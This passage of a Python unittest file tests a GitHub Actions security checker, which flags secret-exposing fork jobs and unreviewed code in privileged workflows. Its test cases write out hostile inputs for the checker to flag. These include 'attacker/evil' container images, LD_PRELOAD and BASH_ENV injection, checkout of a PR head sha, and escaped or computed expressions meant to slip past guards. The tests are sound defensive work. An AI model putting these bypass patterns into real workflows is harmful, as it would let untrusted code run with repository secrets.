        self.assertEqual(_unguarded_secret_jobs(caller, self.repo(middle=guarded_middle, called=unguarded)), [])
        # An environment cannot sit on a calling job, so the approval check still looks below it.
        ungated = self.GUARDED.replace("    environment:\n", "    env-not:\n")
        self.assertEqual(_ungated_secret_jobs(caller, self.repo(middle=guarded_middle, called=ungated)), ["call"])

    def test_a_call_two_levels_down_is_followed(self) -> None:
        middle = "on:\n  workflow_call:\njobs:\n  inner:\n    uses: ./.github/workflows/called.yml\n    secrets: inherit\n"
        caller = self.CALLER.replace("called.yml", "middle.yml")
        self.assertEqual(_ungated_secret_jobs(caller, self.repo(middle=middle, called=self.GUARDED)), [])
        ungated = self.GUARDED.replace("    environment:\n", "    env-not:\n")
        self.assertEqual(_ungated_secret_jobs(caller, self.repo(middle=middle, called=ungated)), ["call"])


class TestPrivilegedWorkflowsFailClosed(unittest.TestCase):
    """Reviewed bodies and pins stay byte for byte the same in each case below,
    while the job runs code nobody reviewed."""

    CHECKOUT = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262"
    REVIEWED_BODY = "echo reviewed"

    def workflow(self, job: str = "", step: str = "", top: str = "") -> str:
        return (
            "on:\n  workflow_run:\n    workflows: [Release]\n"
            f"{top}"
            "jobs:\n  a:\n    runs-on: ubuntu-latest\n"
            f"{job}"
            "    steps:\n"
            f"      - uses: {self.CHECKOUT}\n"
            f"{step}"
            f"      - run: {self.REVIEWED_BODY}\n"
        )

    def flagged(self, text: str) -> bool:
        with mock.patch.dict(REVIEWED_SCRIPTS, {hashlib.sha256(self.REVIEWED_BODY.encode()).hexdigest(): "test"}):
            return _references_pr_head(text)

    def test_the_baseline_passes(self) -> None:
        self.assertFalse(self.flagged(self.workflow()))

    def test_a_job_container_or_service_image_is_flagged(self) -> None:
        for job in (
            "    container: attacker/evil:latest\n",
            "    container:\n      image: attacker/evil@sha256:" + "0" * 64 + "\n",
            "    services:\n      db:\n        image: attacker/evil:latest\n",
        ):
            with self.subTest(job=job):
                self.assertTrue(self.flagged(self.workflow(job=job)))

    def test_a_runner_github_does_not_host_is_flagged(self) -> None:
        for runs_on in ("self-hosted", "[self-hosted, linux]", "{group: builders}", "${{ inputs.runner }}"):
            with self.subTest(runs_on=runs_on):
                text = self.workflow().replace("runs-on: ubuntu-latest", f"runs-on: {runs_on}")
                self.assertTrue(self.flagged(text))

    def test_a_hosted_name_with_a_label_github_does_not_reserve_is_flagged(self) -> None:
        for runs_on in ("ubuntu-22.04-selfhosted", "ubuntu-0owned", "windows-2022.evil", "macos-14-arm64-mine",
                        "ubuntu-0", "ubuntu-99", "ubuntu-024.04", "ubuntu-24.04-large", "ubuntu-latest-arm",
                        "windows-11", "macos-latest-xlarge", "macos-14-intel", "ubuntu-latest-8-cores"):
            with self.subTest(runs_on=runs_on):
                text = self.workflow().replace("runs-on: ubuntu-latest", f"runs-on: {runs_on}")
                self.assertTrue(self.flagged(text))

    def test_documented_hosted_runners_pass(self) -> None:
        for runs_on in ("ubuntu-24.04", "ubuntu-24.04-arm", "windows-2022", "windows-11-arm",
                        "macos-14-xlarge", "macos-15-intel", "macos-latest-large"):
            with self.subTest(runs_on=runs_on):
                text = self.workflow().replace("runs-on: ubuntu-latest", f"runs-on: {runs_on}")
                self.assertFalse(self.flagged(text))

    def test_checkout_inputs_that_pick_other_code_are_flagged(self) -> None:
        for inputs in (
            "repository: attacker/evil\n          ref: main",
            "ref: main",
            "ref: 0123456789abcdef0123456789abcdef01234567",
            "submodules: recursive",
            "ssh-key: ${{ secrets.DEPLOY_KEY }}",
            "token: ${{ secrets.PAT }}",
        ):
            with self.subTest(inputs=inputs):
                text = self.workflow().replace(
                    f"      - uses: {self.CHECKOUT}\n",
                    f"      - uses: {self.CHECKOUT}\n        with:\n          {inputs}\n",
                )
                self.assertTrue(self.flagged(text))

    def test_reviewed_checkout_inputs_pass(self) -> None:
        text = self.workflow().replace(
            f"      - uses: {self.CHECKOUT}\n",
            f"      - uses: {self.CHECKOUT}\n        with:\n          fetch-depth: 0\n          persist-credentials: false\n",
        )
        self.assertFalse(self.flagged(text))

    def test_env_a_program_reads_to_run_other_code_is_flagged(self) -> None:
        for name in ("BASH_ENV", "ENV", "LD_PRELOAD", "NODE_OPTIONS", "PYTHONSTARTUP", "GIT_SSH_COMMAND", "PATH"):
            for where in ("top", "job", "step"):
                with self.subTest(name=name, where=where):
                    env = f"env:\n  {name}: /tmp/x\n"
                    if where == "top":
                        text = self.workflow(top=env)
                    elif where == "job":
                        text = self.workflow(job="    " + env.replace("\n  ", "\n      "))
                    else:
                        text = self.workflow().replace(
                            f"      - run: {self.REVIEWED_BODY}\n",
                            f"      - run: {self.REVIEWED_BODY}\n        env:\n          {name}: /tmp/x\n",
                        )
                    self.assertTrue(self.flagged(text))

    def test_unknown_workflow_job_and_step_keys_are_flagged(self) -> None:
        cases = (
            self.workflow(top="defaults:\n  run:\n    shell: bash\n    unknown: x\n"),
            self.workflow(job="    strategy:\n      matrix:\n        x: [1]\n"),
            self.workflow(job="    secrets: inherit\n"),
            self.workflow().replace(
                f"      - run: {self.REVIEWED_BODY}\n", f"      - run: {self.REVIEWED_BODY}\n        unknown: x\n"
            ),
        )
        for text in cases:
            with self.subTest(text=text):
                self.assertTrue(self.flagged(text))

    def test_every_reviewed_action_names_its_reviewed_inputs(self) -> None:
        self.assertEqual(set(REVIEWED_INPUTS), REVIEWED_USES)

    def test_the_downstream_sign_off_check_passes(self) -> None:
        # The sign-off workflow a downstream copy of this repository runs.
        dco = (
            "name: dco\n"
            "on:\n  pull_request_target:\n    types: [opened, synchronize, reopened]\n"
            "permissions:\n  contents: read\n  pull-requests: read\n"
            "jobs:\n  signoff:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - name: Check Signed-off-by on every commit\n        shell: bash\n        env:\n"
            "          NUMBER: ${{ github.event.pull_request.number }}\n"
            "          BASE: ${{ github.event.pull_request.base.sha }}\n"
            "          REPO: ${{ github.repository }}\n"
            "          GH_TOKEN: ${{ github.token }}\n"
            "          UPSTREAM: https://github.com/pipeshub-ai/pipeshub-ai.git\n"
            "        run: echo reviewed\n"
        )
        self.assertEqual(_unreviewed_parts(yaml.load(dco, Loader=_StrictLoader)), [])

class TestUnguardedSecretJobs(unittest.TestCase):
    def test_a_guarded_job_does_not_cover_an_unguarded_one(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  guarded:\n"
            "    if: >-\n"
            "      github.event_name != 'pull_request' ||\n"
            "      github.event.pull_request.head.repo.full_name == github.repository\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  unguarded:\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["unguarded"])

    def test_guard_in_a_step_condition_does_not_count(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  build:\n"
            "    steps:\n"
            "      - if: github.event.pull_request.head.repo.full_name == github.repository\n"
            "        run: echo ok\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["build"])

    def test_workflow_level_secrets_and_inherited_secrets_count(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "env:\n"
            "  TOKEN: ${{ secrets.API_KEY }}\n"
            "jobs:\n"
            "  plain:\n"
            "    steps:\n"
            "      - run: echo hi\n"
            "  reusable:\n"
            "    uses: ./.github/workflows/x.yml\n"
            "    secrets: inherit\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["plain", "reusable"])

    def test_job_header_with_trailing_comment_is_checked(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  unguarded: # integration job\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["unguarded"])

    def test_secret_references_in_any_case_and_syntax(self) -> None:
        for reference in (
            "${{ secrets.api_key }}",
            "${{ secrets['API_KEY'] }}",
            '${{ secrets["api_key"] }}',
            "${{ toJSON(secrets) }}",
            "${{ secrets.GITHUB_TOKEN || secrets.API_KEY }}",
            "${{ format('{0}', secrets.API_KEY) }}",
        ):
            with self.subTest(reference=reference):
                workflow = f"on:\n  pull_request:\njobs:\n  build:\n    steps:\n      - run: echo {reference}\n"
                self.assertEqual(_unguarded_secret_jobs(workflow), ["build"])
        for token in (
            "${{ secrets.github_token }}",
            "${{ secrets['GITHUB_TOKEN'] }}",
            "${{ contains(github.event.head_commit.message, 'secrets') }}",
            "no secrets here",
        ):
            with self.subTest(reference=token):
                workflow = f"on:\n  pull_request:\njobs:\n  build:\n    steps:\n      - run: echo {token}\n"
                self.assertEqual(_unguarded_secret_jobs(workflow), [])

    def test_conditions_are_judged_by_what_they_admit(self) -> None:
        guard = "github.event.pull_request.head.repo.full_name == github.repository"
        admits_forks = [
            f"github.event_name == 'pull_request' || {guard}",
            f"always() || {guard}",
            f"!({guard})",
            f"({guard} || github.actor == 'bot') && success()",
            f"github.event_name == 'Pull_Request' || {guard}",
            "github.event_name != 'push'",
            "always()",
        ]
        keeps_forks_out = [
            guard,
            f"${{{{ {guard} }}}}",
            "github.repository == github.event.pull_request.head.repo.full_name",
            f"github.event_name != 'pull_request' || ({guard} && !contains(github.event.pull_request.labels.*.name, 'x'))",
            "github.event_name == 'schedule' || github.event_name == 'workflow_dispatch'",
        ]
        for condition in admits_forks + keeps_forks_out:
            with self.subTest(condition=condition):
                workflow = (
                    "on:\n  pull_request:\njobs:\n  build:\n"
                    f"    if: >-\n      {condition}\n"
                    "    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
                )
                expected = ["build"] if condition in admits_forks else []
                self.assertEqual(_unguarded_secret_jobs(workflow), expected)

    def test_jobs_indented_by_four_spaces_are_checked(self) -> None:
        guard = "github.event.pull_request.head.repo.full_name == github.repository"
        workflow = (
            "on:\n"
            "    pull_request:\n"
            "jobs:\n"
            "    guarded:\n"
            f"        if: {guard}\n"
            "        steps:\n"
            "            - run: echo ${{ secrets.API_KEY }}\n"
            "    unguarded:\n"
            "        steps:\n"
            "            - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["unguarded"])

    def test_every_way_of_writing_the_trigger_is_recognised(self) -> None:
        job = "jobs:\n  build:\n    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
        for on in (
            "on: pull_request\n",
            "on: [push, pull_request]\n",
            "on:\n  - push\n  - pull_request\n",
            "on:\n  pull_request:\n    branches: [main]\n",
            "'on':\n  pull_request: # comment\n",
        ):
            with self.subTest(on=on):
                self.assertEqual(_unguarded_secret_jobs(on + job), ["build"])
        for on in ("on: pull_request_target\n", "on: [push]\n", "on:\n  push:\n"):
            with self.subTest(on=on):
                self.assertEqual(_unguarded_secret_jobs(on + job), [])
        for on in ("on: pull_request_target\n", "on: [push, workflow_run]\n", "on:\n  workflow_run:\n"):
            with self.subTest(privileged=on):
                self.assertTrue(_PRIVILEGED_TRIGGER.search(on))

    def test_jobs_without_secrets_and_non_pull_request_workflows_pass(self) -> None:
        no_secrets = "on:\n  pull_request:\njobs:\n  lint:\n    steps:\n      - run: echo ${{ secrets.GITHUB_TOKEN }}\n"
        push_only = "on:\n  push:\njobs:\n  deploy:\n    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
        self.assertEqual(_unguarded_secret_jobs(no_secrets), [])
        self.assertEqual(_unguarded_secret_jobs(push_only), [])



class TestPinnedPrivilegedWorkflows(unittest.TestCase):
    PRIVILEGED = "on:\n  pull_request_target:\njobs:\n  check:\n    steps:\n      - run: echo ok\n"

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)

    def workflow(self, name: str, text: str) -> Path:
        path = self.dir / name
        path.write_bytes(text.encode("utf-8"))
        return path

    def pin(self, text: str) -> str:
        return hashlib.sha256(text.encode("utf-8")).hexdigest()

    def test_a_pinned_file_that_is_absent_passes(self) -> None:
        other = self.workflow("ci.yml", "on:\n  push:\njobs: {}\n")
        self.assertEqual(_unsigned_privileged_workflows([other], set(), {"dco.yml": self.pin(self.PRIVILEGED)}), [])

    def test_the_pinned_file_passes(self) -> None:
        dco = self.workflow("dco.yml", self.PRIVILEGED)
        self.assertEqual(_unsigned_privileged_workflows([dco], set(), {"dco.yml": self.pin(self.PRIVILEGED)}), [])

    def test_a_changed_file_fails_and_names_both_hashes(self) -> None:
        changed = self.PRIVILEGED + "      - run: gh pr checkout 1\n"
        dco = self.workflow("dco.yml", changed)
        offenders = _unsigned_privileged_workflows([dco], set(), {"dco.yml": self.pin(self.PRIVILEGED)})
        self.assertEqual(len(offenders), 1)
        self.assertIn(self.pin(self.PRIVILEGED), offenders[0])
        self.assertIn(self.pin(changed), offenders[0])
        self.assertIn("security reviewer", offenders[0])

    def test_a_privileged_workflow_of_another_name_fails(self) -> None:
        other = self.workflow("signoff.yml", self.PRIVILEGED)
        offenders = _unsigned_privileged_workflows([other], set(), {"dco.yml": self.pin(self.PRIVILEGED)})
        self.assertEqual(offenders, ["signoff.yml: privileged trigger with no security sign-off"])

    def test_the_name_allowlist_still_admits_its_own_workflows(self) -> None:
        probe = self.workflow("post-release-probe.yml", "on:\n  workflow_run:\njobs: {}\n")
        self.assertEqual(_unsigned_privileged_workflows([probe], {"post-release-probe.yml"}, {}), [])

    CALLER = ("on:\n  pull_request_target:\njobs:\n  guard:\n    uses: ./.github/workflows/reader.yml\n"
              "    permissions:\n      contents: read\n    cache-mode: read\n")
    READER = "on:\n  workflow_call:\njobs:\n  r:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo data\n"

    def _caller(self, caller: str = CALLER, reader: str = READER) -> Path:
        self.workflow("reader.yml", reader)
        return self.workflow("caller.yml", caller)

    def test_a_pinned_caller_of_a_pinned_reader_is_exempt(self) -> None:
        caller = self._caller()
        self.assertTrue(_calls_only_pinned_data_readers(
            caller, {"caller.yml": self.pin(self.CALLER)}, {"reader.yml": self.pin(self.READER)}))

    def test_an_edited_reader_loses_the_exemption(self) -> None:
        caller = self._caller(reader=self.READER + "      - run: gh pr checkout 1\n")
        self.assertFalse(_calls_only_pinned_data_readers(
            caller, {"caller.yml": self.pin(self.CALLER)}, {"reader.yml": self.pin(self.READER)}))

    def test_an_edited_or_unpinned_caller_loses_the_exemption(self) -> None:
        edited = self.CALLER + "  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"
        readers = {"reader.yml": self.pin(self.READER)}
        caller = self._caller(caller=edited)
        self.assertFalse(_calls_only_pinned_data_readers(caller, {"caller.yml": self.pin(self.CALLER)}, readers))
        self.assertFalse(_calls_only_pinned_data_readers(caller, {"caller.yml": self.pin(edited)}, readers))
        self.assertFalse(_calls_only_pinned_data_readers(self._caller(), {}, readers))

    def test_a_caller_of_an_unpinned_or_remote_workflow_is_not_exempt(self) -> None:
        for uses in ("./.github/workflows/other.yml", "org/repo/.github/workflows/reader.yml@main",
                     "./.github/workflows/../workflows/reader.yml"):
            text = self.CALLER.replace("./.github/workflows/reader.yml", uses)
            with self.subTest(uses=uses):
                self.assertFalse(_calls_only_pinned_data_readers(
                    self._caller(caller=text), {"caller.yml": self.pin(text)}, {"reader.yml": self.pin(self.READER)}))

    def test_a_caller_that_passes_secrets_or_write_permissions_is_not_exempt(self) -> None:
        readers = {"reader.yml": self.pin(self.READER)}
        base = "on:\n  pull_request_target:\njobs:\n  guard:\n    uses: ./.github/workflows/reader.yml\n    cache-mode: read\n"
        for extra in ("    permissions:\n      contents: read\n    secrets: inherit\n",
                      "    permissions:\n      contents: write\n",
                      "    permissions: write-all\n",
                      "",  # no permissions block: the repository's default token
                      "    permissions:\n      contents: read\n    with:\n      key: ${{ secrets.API_KEY }}\n",
                      "    permissions:\n      contents: read\n    with:\n      sha: ${{ github.event.pull_request.head.sha }}\n"):
            text = base + extra
            with self.subTest(extra=extra):
                self.assertFalse(_calls_only_pinned_data_readers(
                    self._caller(caller=text), {"caller.yml": self.pin(text)}, readers))
        for ok in ("    permissions: {}\n", "    permissions:\n      contents: read\n      pull-requests: read\n"):
            text = base + ok
            with self.subTest(ok=ok):
                self.assertTrue(_calls_only_pinned_data_readers(
                    self._caller(caller=text), {"caller.yml": self.pin(text)}, readers))

    def test_a_caller_that_does_not_cap_the_cache_to_read_only_is_not_exempt(self) -> None:
        readers = {"reader.yml": self.pin(self.READER)}
        head = "on:\n  pull_request_target:\n"
        job = "jobs:\n  guard:\n    uses: ./.github/workflows/reader.yml\n    permissions:\n      contents: read\n"
        for label, text in (
            ("no cache-mode anywhere", head + job),
            ("workflow-level write only", head + "cache-mode: write\n" + job),
            ("workflow-level write-only", head + "cache-mode: write-only\n" + job),
            ("workflow-level read does not cap the job", head + "cache-mode: read\n" + job),
            ("job write", head + job + "    cache-mode: write\n"),
            ("job write-only", head + job + "    cache-mode: write-only\n"),
            ("job write over workflow read", head + "cache-mode: read\n" + job + "    cache-mode: write\n"),
            ("job expression", head + job + "    cache-mode: ${{ inputs.mode }}\n"),
        ):
            with self.subTest(label=label):
                self.assertFalse(_calls_only_pinned_data_readers(
                    self._caller(caller=text), {"caller.yml": self.pin(text)}, readers))
        for mode in ("read", "none"):
            text = head + "cache-mode: write\n" + job + f"    cache-mode: {mode}\n"  # the job's value is the one that counts
            with self.subTest(mode=mode):
                self.assertTrue(_calls_only_pinned_data_readers(
                    self._caller(caller=text), {"caller.yml": self.pin(text)}, readers))

    def test_extra_pins_come_from_an_optional_file_and_a_bad_one_fails(self) -> None:
        pins = self.dir / "pins.json"
        self.assertEqual(_extra_pins(pins, "privileged"), {})
        pins.write_text(json.dumps({"privileged": {"a.yml": "0" * 64}}), encoding="utf-8")
        self.assertEqual(_extra_pins(pins, "privileged"), {"a.yml": "0" * 64})
        self.assertEqual(_extra_pins(pins, "pr_data_readers"), {})
        pins.write_text(json.dumps({"privileged": {"a.yml": "not-a-digest"}}), encoding="utf-8")
        with self.assertRaises(ValueError):
            _extra_pins(pins, "privileged")

    def test_extra_reviewed_scripts_and_env_names_come_from_the_optional_file(self) -> None:
        pins = self.dir / "pins.json"
        self.assertEqual(_extra_names(pins), frozenset())
        pins.write_text(json.dumps({"reviewed_env_names": ["A_B"]}), encoding="utf-8")
        self.assertEqual(_extra_names(pins), frozenset({"A_B"}))
        self.assertEqual(_extra_pins(pins, "reviewed_scripts"), {})
        pins.write_text(json.dumps({"reviewed_scripts": {"x.yml: s": "0" * 64}}), encoding="utf-8")
        self.assertEqual(_extra_pins(pins, "reviewed_scripts"), {"x.yml: s": "0" * 64})
        for bad in (["bash -c x"], ["lower"], "A", [1]):
            with self.subTest(bad=bad):
                pins.write_text(json.dumps({"reviewed_env_names": bad}), encoding="utf-8")
                with self.assertRaises(ValueError):
                    _extra_names(pins)

    def test_the_repository_data_reader_pins_are_full_sha256_digests(self) -> None:
        for name, digest in PINNED_PR_DATA_READERS.items():
            with self.subTest(name=name):
                self.assertRegex(digest, r"^[0-9a-f]{64}$")

    MERGED = (
        "on:\n  pull_request_target:\n    types: [closed, labeled]\n    branches: [main]\n"
        "permissions: {}\n"
        "jobs:\n  backport:\n"
        "    if: >-\n      github.event.pull_request.merged == true &&\n"
        "      (github.event.action == 'closed' || startsWith(github.event.label.name, 'backport '))\n"
        "    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n"
        "    steps:\n"
        "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
        "        with:\n          fetch-depth: 0\n          token: ${{ secrets.BACKPORT_TOKEN || github.token }}\n"
        "          persist-credentials: true\n"
        "      - env:\n          NUMBER: ${{ github.event.pull_request.number }}\n"
        "        run: echo \"$NUMBER\" > /dev/null\n"
        "      - uses: korthout/backport-action@9dce6d167545b056008566103faa694b173d3b3f\n"
        "        with:\n          label_pattern: '^backport (release/.*)$'\n"
        "          pull_title: ${{ github.event.pull_request.title }}\n"
    )
    MERGED_BODY = 'echo "$NUMBER" > /dev/null'

    def _merged(self, text: str, pin: str | None = None) -> bool:
        path = self.workflow("backport.yml", text)
        with mock.patch.dict(REVIEWED_SCRIPTS, {hashlib.sha256(self.MERGED_BODY.encode()).hexdigest(): "test"}):
            return _runs_only_on_merged_pull_requests(path, {"backport.yml": self.pin(text if pin is None else pin)})

    def test_the_exemptions_checkout_allowance_holds_for_the_reviewed_checkout_pin_and_any_case(self) -> None:
        pinned = self.MERGED.replace("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
            "actions/checkout@11d5960a326750d5838078e36cf38b85af677262")
        self.assertNotEqual(pinned, self.MERGED)
        self.assertTrue(self._merged(pinned))
        self.assertTrue(self._merged(pinned.replace("fetch-depth", "FETCH-DEPTH")))
        self.assertFalse(self._merged(pinned.replace("fetch-depth: 0", "ref: refs/pull/1/merge")))

    def test_a_pinned_merge_time_workflow_is_exempt(self) -> None:
        self.assertTrue(_references_pr_head(self.MERGED), "the full check must still flag it, or this is untested")
        self.assertTrue(self._merged(self.MERGED))

    def test_an_unpinned_or_edited_merge_time_workflow_is_not_exempt(self) -> None:
        path = self.workflow("backport.yml", self.MERGED)
        self.assertFalse(_runs_only_on_merged_pull_requests(path, {}))
        self.assertFalse(self._merged(self.MERGED + "      - run: echo edited\n", pin=self.MERGED))

    def test_a_job_that_can_run_before_the_merge_is_not_exempt(self) -> None:
        guard = "      github.event.pull_request.merged == true &&\n"
        for label, text in (
            ("no merged guard", self.MERGED.replace(guard, "")),
            ("merged guard on one || branch only", self.MERGED.replace(
                guard + "      (github.event.action == 'closed' || startsWith(github.event.label.name, 'backport '))\n",
                "      (github.event.pull_request.merged == true && github.event.action == 'closed') ||\n"
                "      startsWith(github.event.label.name, 'backport ')\n")),
            ("merged == false", self.MERGED.replace("merged == true", "merged == false")),
            ("merged != true", self.MERGED.replace("merged == true", "merged != true")),
            ("guard inside a negation", self.MERGED.replace(
                "github.event.pull_request.merged == true &&", "!(github.event.pull_request.merged == true) &&")),
            ("no job condition", self.MERGED.replace(
                "    if: >-\n" + guard
                + "      (github.event.action == 'closed' || startsWith(github.event.label.name, 'backport '))\n", "")),
        ):
            with self.subTest(label=label):
                self.assertFalse(self._merged(text))

    def test_other_triggers_and_types_are_not_exempt(self) -> None:
        for label, old, new in (
            ("synchronize", "types: [closed, labeled]", "types: [closed, synchronize]"),
            ("opened", "types: [closed, labeled]", "types: [opened]"),
            ("no types (every activity)", "    types: [closed, labeled]\n", ""),
            ("a second trigger", "    branches: [main]\n", "    branches: [main]\n  workflow_run:\n    workflows: [x]\n"),
            ("pull_request", "pull_request_target:", "pull_request:"),
        ):
            with self.subTest(label=label):
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_a_head_ref_or_another_tree_is_not_exempt(self) -> None:
        checkout = "        with:\n          fetch-depth: 0\n"
        for label, old, new in (
            ("head sha", checkout, checkout + "          ref: ${{ github.event.pull_request.head.sha }}\n"),
            ("base ref input", checkout, checkout + "          ref: main\n"),
            ("another repository", checkout, checkout + "          repository: someone/fork\n"),
            ("submodules", checkout, checkout + "          submodules: true\n"),
            ("refs/pull in a script", "> /dev/null\n", "> /dev/null\n      - run: git fetch origin refs/pull/1/head\n"),
            ("head object", "> /dev/null\n", "> /dev/null\n      - run: echo '${{ toJSON(github.event.pull_request.head) }}'\n"),
            ("head_ref", "> /dev/null\n", "> /dev/null\n      - run: echo ${{ github.head_ref }}\n"),
        ):
            with self.subTest(label=label):
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_a_head_read_only_the_parsed_strings_show_is_not_exempt(self) -> None:
        self.assertTrue(self._merged(self.MERGED))
        number = "NUMBER: ${{ github.event.pull_request.number }}"
        title = "pull_title: ${{ github.event.pull_request.title }}"
        for label, old, new in (
            ("escaped head in a double-quoted scalar", number,
             'NUMBER: "${{ github.event.pull_request.he\\u0061d.sha }}"'),
            ("escaped refs/pull in an input", title, 'pull_title: "refs/pull\\u002f1/merge"'),
            ("computed index by format()", number,
             "NUMBER: ${{ github.event.pull_request[format('he{0}', 'ad')].sha }}"),
            ("computed index by an operator", number, "NUMBER: ${{ github.event.pull_request.head[true && 'sha'] }}"),
            ("a string built by join()", title, "pull_title: ${{ join(github.event.pull_request.labels.*.name) }}"),
            ("a spliced expression", title, "pull_title: refs/${{ 'pull' }}/1/merge"),
            ("the event file by expression", number, "NUMBER: ${{ github.event_path }}"),
        ):
            with self.subTest(label=label):
                self.assertIn(old, self.MERGED)
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_a_run_body_or_env_name_nobody_reviewed_is_not_exempt(self) -> None:
        body = 'run: echo "$NUMBER" > /dev/null'
        for label, old, new in (
            ("jq on the event file", body,
             'run: |\n          sha=$(jq -r .pull_request.head.sha "$GITHUB_EVENT_PATH")\n'
             '          git fetch origin "$sha" && git checkout "$sha"'),
            ("a ref built in the shell", body,
             "run: git fetch origin \"$(printf '%s/%s/%s/%s' refs pull \"$NUMBER\" merge)\""),
            ("a computed index spliced into a body", body,
             "run: echo ${{ github.event.pull_request.head[true && 'sha'] }}"),
            ("an escaped head in a double-quoted body", body,
             'run: "echo ${{ github.event.pull_request.he\\u0061d.sha }}"'),
            ("BASH_ENV on the step", "          NUMBER:",
             "          BASH_ENV: ${{ github.event.pull_request.body }}\n          NUMBER:"),
            ("LD_PRELOAD on the job", "    runs-on: ubuntu-latest\n",
             "    runs-on: ubuntu-latest\n    env:\n      LD_PRELOAD: /tmp/x.so\n"),
            ("NODE_OPTIONS on the workflow", "permissions: {}\n",
             "permissions: {}\nenv:\n  NODE_OPTIONS: --require /tmp/x\n"),
        ):
            with self.subTest(label=label):
                self.assertIn(old, self.MERGED)
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_a_quoted_constant_is_not_the_merged_guard(self) -> None:
        condition = (
            "    if: >-\n      github.event.pull_request.merged == true &&\n"
            "      (github.event.action == 'closed' || startsWith(github.event.label.name, 'backport '))\n"
        )
        self.assertIn(condition, self.MERGED)
        self.assertTrue(self._merged(self.MERGED.replace(condition, "    if: github.event.pull_request.merged == true\n")))
        # YAML leaves a single-quoted expression string, which GitHub reads as a non-empty constant: true.
        for quoted in ("    if: \"'github.event.pull_request.merged == true'\"\n",
                       "    if: \"'github.event.pull_request.merged == true' && true\"\n",
                       "    if: '''github.event.pull_request.merged == true'''\n"):
            with self.subTest(quoted=quoted):
                self.assertFalse(self._merged(self.MERGED.replace(condition, quoted)))

    def test_a_quoted_constant_is_not_the_fork_guard(self) -> None:
        for condition in ("'github.event.pull_request.head.repo.full_name == github.repository'",
                          '"github.event.pull_request.head.repo.full_name == github.repository"'):
            with self.subTest(condition=condition):
                self.assertTrue(_admits_forks({"if": condition}, UNTRUSTED_PULL_REQUEST_EVENTS))
        self.assertFalse(_admits_forks(
            {"if": "github.event.pull_request.head.repo.full_name == github.repository"}, UNTRUSTED_PULL_REQUEST_EVENTS))

    def test_a_checkout_of_another_tree_in_any_case_is_not_exempt(self) -> None:
        checkout = "        with:\n          fetch-depth: 0\n"
        action = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
        for label, old, new in (
            ("REF", checkout, checkout + "          REF: alternate-base-branch\n"),
            ("Repository and Ref", checkout, checkout + "          Repository: someone/payload\n          Ref: main\n"),
            ("Actions/Checkout", action + checkout,
             "Actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n" + checkout
             + "          repository: someone/payload\n          ref: main\n"),
            ("github-server-url", checkout, checkout + "          github-server-url: https://git.example\n"),
            ("ssh-known-hosts", checkout, checkout + "          ssh-known-hosts: example.com ssh-ed25519 AAAA\n"),
            ("ssh-user", checkout, checkout + "          ssh-user: someone\n"),
            ("an input this does not know", checkout, checkout + "          some-future-input: x\n"),
        ):
            with self.subTest(label=label):
                self.assertIn(old, self.MERGED)
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_a_checkout_spelled_another_way_is_still_a_checkout(self) -> None:
        old = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n"
        sha = "@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: alternate-base-branch\n"
        self.assertIn(old, self.MERGED)
        for spelling in ("actions/checkout/", "Actions/Checkout/", "actions//checkout", "actions/checkout/.",
                         "actions/./checkout", "actions/checkout/sub"):
            with self.subTest(spelling=spelling):
                self.assertFalse(self._merged(self.MERGED.replace(old, spelling + sha)))

    def test_a_reviewed_action_spelled_another_way_keeps_its_input_allowlist(self) -> None:
        for uses in ("actions/github-script/@f28e40c7f34bde8b3046d885e986cb6290c5673b",
                     "Actions/GitHub-Script@f28e40c7f34bde8b3046d885e986cb6290c5673b # v8"):
            with self.subTest(uses=uses):
                self.assertEqual(_unreviewed_step("s", {"uses": uses, "with": {"debug": "true"}}),
                                 [f"s: {uses.split('@', 1)[0]} input 'debug'"])

    def test_a_script_input_in_any_case_is_hashed(self) -> None:
        old = "      - uses: korthout/backport-action@9dce6d167545b056008566103faa694b173d3b3f\n"
        self.assertIn(old, self.MERGED)
        for key in ("Script", "SCRIPT", "Run"):
            text = self.MERGED.replace(
                old, f"      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n"
                     f"        with:\n          {key}: return 1\n" + old)
            with self.subTest(key=key):
                self.assertIn(hashlib.sha256(b"return 1").hexdigest(), _unreviewed_scripts(yaml.safe_load(text)))
                self.assertFalse(self._merged(text))

    def test_a_pull_request_field_that_can_name_the_head_is_not_exempt(self) -> None:
